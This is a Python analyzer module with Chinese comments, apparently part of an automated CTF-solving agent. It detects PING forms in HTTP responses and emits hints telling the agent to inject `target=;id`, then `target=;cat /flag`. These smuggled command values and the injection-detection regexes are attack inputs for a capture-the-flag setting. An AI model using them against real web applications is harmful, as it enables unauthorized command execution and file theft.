"""command-template-injection 技能的分析器：PING 表单 / <pre> 输出 oracle → 精确下一步。

产出（正向）：当观察里出现 PING 表单或 `<pre>`/`<textarea>` 输出块时，
直接提示：输出在 `<pre>` 里，先 `target=;id` 看 uid 再 `target=;cat /flag`，不要只比页面长度。
"""

from __future__ import annotations

import re
from typing import Any, Dict, List

PING_FORM_RE = re.compile(r"(?i)(<h1>\s*ping\s*</h1>|ping\s*的地址|placeholder=[^>]*ping|name=[\"']target[\"']|PING\s+[0-9a-f.:]+)")
PRE_BLOCK_RE = re.compile(r"<pre[^>]*>|<textarea[^>]*>")
# 命令回显特征（id/uid 输出）
CMD_ECHO_RE = re.compile(r"(?i)(uid=\d+|www-data|groups=)")


def _observation_text(item: Dict[str, Any]) -> str:
    tr = item.get("tool_result")
    if isinstance(tr, dict):
        return str(tr.get("output") or "") or str(item.get("observation") or "")
    return str(item.get("observation") or "")


def _ping_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    for item in history or []:
        if item.get("observation") is None:
            continue
        text = _observation_text(item)
        if not PING_FORM_RE.search(text):
            continue
        return [{
            "id": "cmd-ping-oracle",
            "text": (
                "[命令注入] 检测到 PING 表单（target 参数）。命令输出在 `<pre>`/`<textarea>` 里。"
                "请先做最小 oracle：POST `target=;id`，看 `<pre>` 是否出现 `uid=`（命中即注入成立）；"
                "再 POST `target=;cat /flag` 读 flag。**必须看 `<pre>` 正文内容，不能只比页面长度**。"
            ),
            "data": {"form": "target", "oracle": ";id", "read": ";cat /flag"},
        }]
    return []


def _pre_output_note(history: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """页面带 <pre> 输出块但多次响应长度相同 ⇒ 提醒检查 <pre> 内容而非长度。"""
    requests = [it for it in history or [] if it.get("action") == "http_request"
                and it.get("observation") is not None]
    if len(requests) < 3:
        return []
    has_pre = any(PRE_BLOCK_RE.search(_observation_text(it)) for it in requests)
    if not has_pre:
        return []
    lengths = {((it.get("tool_result") or {}).get("metadata") or {}).get("body_bytes_read")
               for it in requests}
    if len(lengths) > 1:
        return []  # 长度有变化，说明已在区分
    return [{
        "id": "cmd-check-pre-output",
        "text": (
            "[命令注入] 多次响应长度相同，但页面里有 `<pre>`/`<textarea>` 输出块。"
            "oracle 在 `<pre>` 的**内容**里：先发 `target=;id`（或 `?param=;id`）看是否出现 `uid=`，"
            "不要只比页面长度。"
        ),
        "data": {},
    }]


def analyze(history: List[Dict[str, Any]], facts: Dict[str, Any]) -> List[Dict[str, Any]]:
    notes = _ping_note(list(history or []))
    notes.extend(_pre_output_note(list(history or [])))
    return notes
